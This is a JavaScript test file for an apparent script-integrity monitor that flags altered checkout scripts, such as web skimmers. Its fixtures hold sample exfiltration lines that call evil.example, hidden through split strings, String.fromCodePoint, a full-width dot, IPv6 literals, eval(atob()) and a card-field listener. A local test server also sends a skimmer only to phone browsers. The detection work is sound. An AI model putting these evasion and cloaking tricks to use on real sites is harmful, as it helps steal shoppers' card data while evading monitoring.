'use strict';
// A file on a path that usually makes a change a note (a known vendor, a Tag Manager container,
// served in two versions) is still HIGH in strict mode when its code changes, whatever spelling
// the new code uses to name a website. Only a change of strings and numbers stays a note. Each case
// below came back as a note, exit 0, in 0.4.4.
const test = require('node:test');
const assert = require('node:assert');
const http = require('http');
const { scriptRow, compare, confirmChanges } = require('../src');

const u = 'https://shop.example/checkout';
const rowOf = (src, code, extra = {}) => ({ ...scriptRow({ key: src, src, kind: extra.kind }, Buffer.from(code, 'utf8'), src, null, []), ...extra });
const page = (sc, more = {}) => ({ version: 3, pages: { [u]: { final_url: u, scripts: [sc], inline: [], inline_names_hosts: [], targets: [], csp: {}, headers: {}, read_twice: true } }, ...more });
const codesOf = (f) => f.filter(x => x.level !== 'info').map(x => x.level + ':' + x.code);
const alarms = (f) => codesOf(f).length > 0;

const GTM = 'https://www.googletagmanager.com/gtm.js?id=GTM-1';
const NEW_CODE = {
  'an IPv6 literal': 'gtm();fetch("https://[2001:db8:85a3::8a2e:370:7334]/c")',
  'a host split across two strings': "gtm();var a='https://ev';var b='il.example/c';fetch(a+b)",
  'fromCodePoint': 'gtm();fetch(String.fromCodePoint(104,116,116,112,115,58,47,47,101,118,105,108,46,101,120,97,109,112,108,101))',
  'a full-width dot (U+3002)': 'gtm();fetch("https://evil\u3002example/c")',
  'one new statement': 'gtm();steal()',
};

test('Tag Manager on the default quiet list, strict: new code is HIGH in every spelling', async (t) => {
  for (const [name, code] of Object.entries(NEW_CODE)) {
    await t.test(name, () => {
      const lock = page(rowOf(GTM, 'gtm()'), { strict: true });
      const f = compare(lock, page(rowOf(GTM, code)));
      assert.ok(alarms(f), `${name}: ${JSON.stringify(f.map(x => x.code))}`);
    });
  }
  await t.test('Google rebuilding the container (short keys renamed, measured on a public store) is a note', () => {
    const c = (k1, k2) => `gtm({"rules":["AK",[0,"f"],"${k1}",[0,"r"],"${k2}",[0,"q"]],"vtp_trackType":"pageView"})`;
    const lock = page(rowOf(GTM, c('EF', 'DX')), { strict: true });
    assert.deepStrictEqual(codesOf(compare(lock, page(rowOf(GTM, c('EE', 'DW'))))), []);
    // The same container with one new call is HIGH.
    assert.deepStrictEqual(codesOf(compare(lock, page(rowOf(GTM, c('EE', 'DW') + ';document.querySelector("#card").addEventListener("input",grab)')))), ['high:vendor_script_code_changed']);
  });
  await t.test('only a value changed is still a note', () => {
    const lock = page(rowOf(GTM, 'gtm({id:12345})'), { strict: true });
    assert.deepStrictEqual(codesOf(compare(lock, page(rowOf(GTM, 'gtm({id:67890})')))), []);
  });
});

test('a full-width dot and an IPv6 literal are read as the host a browser contacts', () => {
  const r = rowOf('https://cdn.example/a.js', 'fetch("https://evil\u3002example/c");fetch("https://[2001:db8::1]:8443/x")');
  assert.ok(r.names_hosts.includes('evil.example'), r.names_hosts.join(','));
  assert.ok(r.names_hosts.includes('[2001:db8::1]'), r.names_hosts.join(','));
  assert.ok(rowOf('https://cdn.example/a.js', 'fetch(String.fromCodePoint(104,116))').builds_address);
  assert.ok(rowOf('https://cdn.example/a.js', "var a='https://ev';var b='il.example/c';fetch(a+b)").builds_address, 'split host');
  assert.ok(!rowOf('https://cdn.example/a.js', "if(location.origin==='http://localhost')dev()").builds_address, 'localhost is not a cut-off host');
});

test('a new subdomain on a platform that rents subdomains is a new website', () => {
  const src = 'https://cdn.example/widget.js';
  for (const [was, now] of [['shop.square.site', 'skimmer.square.site'], ['docs.notion.site', 'evil.notion.site'], ['a.myshopify.com', 'b.myshopify.com']]) {
    const lock = page(rowOf(src, `x("https://${was}/a")`));
    const f = compare(lock, page(rowOf(src, `x("https://${was}/a");y("https://${now}/c")`)));
    assert.ok(codesOf(f).includes('critical:script_changed_names_new_host'), `${now}: ${codesOf(f)}`);
  }
  // A company's own subdomains stay one company.
  const lock = page(rowOf(src, 'x("https://www.gstatic.com/a")'));
  assert.ok(!codesOf(compare(lock, page(rowOf(src, 'x("https://www.gstatic.com/a");y("https://fonts.gstatic.com/c")')))).some(c => c.startsWith('critical')));
});

test('a first-party file in strict mode: a replaced long string is HIGH; a replaced number is a note', () => {
  const src = 'https://shop.example/app.js';
  const blob = (ch) => `var d="${ch.repeat(220)}";run(d)`;
  const lock = page(rowOf(src, blob('a')), { strict: true });
  assert.deepStrictEqual(codesOf(compare(lock, page(rowOf(src, blob('b'))))), ['high:script_changed']);
  // A per-download token (seen on public stores: a Shopify app proxy's signed values) is a note.
  const tok = (x) => `var t="${x}";run(t)`;
  const lt = page(rowOf(src, tok('CgNpexr_GsFelK-Odaka6bPQ8xDuwMbBJf5ws5bfTQrAne1KpKvMmJ5ErEMhb')), { strict: true });
  assert.deepStrictEqual(codesOf(compare(lt, page(rowOf(src, tok('CoywfWQ17ZWtMX4EJSp1dZ9uizf6zbpnDlDUa7DIOrjamBM-CsUJdTvDbdI5u'))))), []);
  // ...unless the file now decodes it.
  assert.deepStrictEqual(codesOf(compare(lt, page(rowOf(src, tok('CoywfWQ17ZWtMX4EJSp1dZ9uizf6zbpnDlDUa7DIOrjamBM-CsUJdTvDbdI5u') + ';eval(atob(t))')))), ['high:script_now_builds_address']);
  // A cache-buster inside a long URL string (a Shopify app proxy, every five minutes) is a note.
  const cb = (n) => `let src="https://shop.myshopify.com/apps/cm/unified.js?cb=${n}&source=embed";load(src)`;
  assert.deepStrictEqual(codesOf(compare(page(rowOf(src, cb(1797841200000)), { strict: true }), page(rowOf(src, cb(1797841500000))))), []);
  // A new host inside the same string is not.
  assert.ok(codesOf(compare(page(rowOf(src, cb(1)), { strict: true }), page(rowOf(src, cb(1).replace('shop.myshopify.com', 'evil.example'))))).includes('critical:script_changed_names_new_host'));
  // A preload list one file longer (Shopify's checkout preloads.js, measured) is a note.
  const pre = (n) => `preload([${Array.from({ length: n }, (_, i) => `"x9Kd2LmQpZr8vTnB${i}a"`).join(',')}])`;
  assert.deepStrictEqual(codesOf(compare(page(rowOf(src, pre(30)), { strict: true }), page(rowOf(src, pre(31))))), []);
  const n = page(rowOf(src, 'pay(1001)'), { strict: true });
  assert.deepStrictEqual(codesOf(compare(n, page(rowOf(src, 'pay(2002)')))), []);
});

// A server that hands out the recorded bytes on some downloads and new code on others.
async function servesBoth(oldCode, newCode) {
  let n = 0;
  const srv = http.createServer((req, res) => { res.writeHead(200, { 'content-type': 'application/javascript' }); res.end(n++ % 2 ? oldCode : newCode); });
  await new Promise(r => srv.listen(0, '127.0.0.1', r));
  return { src: `http://127.0.0.1:${srv.address().port}/pay.js`, close: () => srv.close() };
}

test('seeing the recorded bytes again does not cancel new code', async () => {
  const s = await servesBoth('pay()', 'pay();steal()');
  try {
    const lock = page(rowOf(s.src, 'pay()'), { strict: true });
    const now = page(rowOf(s.src, 'pay();steal()'));
    const f = await confirmChanges(lock, now, compare(lock, now), { allowPrivate: true });
    assert.deepStrictEqual(codesOf(f), ['high:script_changed'], JSON.stringify(f));
    assert.match(f.find(x => x.code === 'script_changed').detail, /also served the recorded version/);
  } finally { s.close(); }
});

test('the phone copy naming a new website is CRITICAL even when the desktop copy changes on every download', async () => {
  const { snapshot } = require('../src');
  let n = 0, skim = false;
  const srv = http.createServer((req, res) => {
    if (req.url === '/') { res.writeHead(200, { 'content-type': 'text/html' }); return res.end('<script src="/a.js"></script>'); }
    const phone = /iPhone/.test(req.headers['user-agent'] || '');
    res.writeHead(200, { 'content-type': 'application/javascript' });
    // The desktop copy differs on every download (its code too); the phone copy gains a skimmer later.
    res.end(phone && skim ? 'run();fetch("https://evil.example/c")' : `run${n++}()`);
  });
  await new Promise(r => srv.listen(0, '127.0.0.1', r));
  const url = `http://127.0.0.1:${srv.address().port}/`;
  try {
    const opts = { allowPrivate: true, compareAgents: true, learn: true };
    const lock = await snapshot([url], opts);
    skim = true;
    const now = await snapshot([url], opts);
    const f = compare(lock, now);
    assert.ok(codesOf(f).includes('critical:script_differs_by_browser'), JSON.stringify(codesOf(f)));
  } finally { srv.close(); }
});
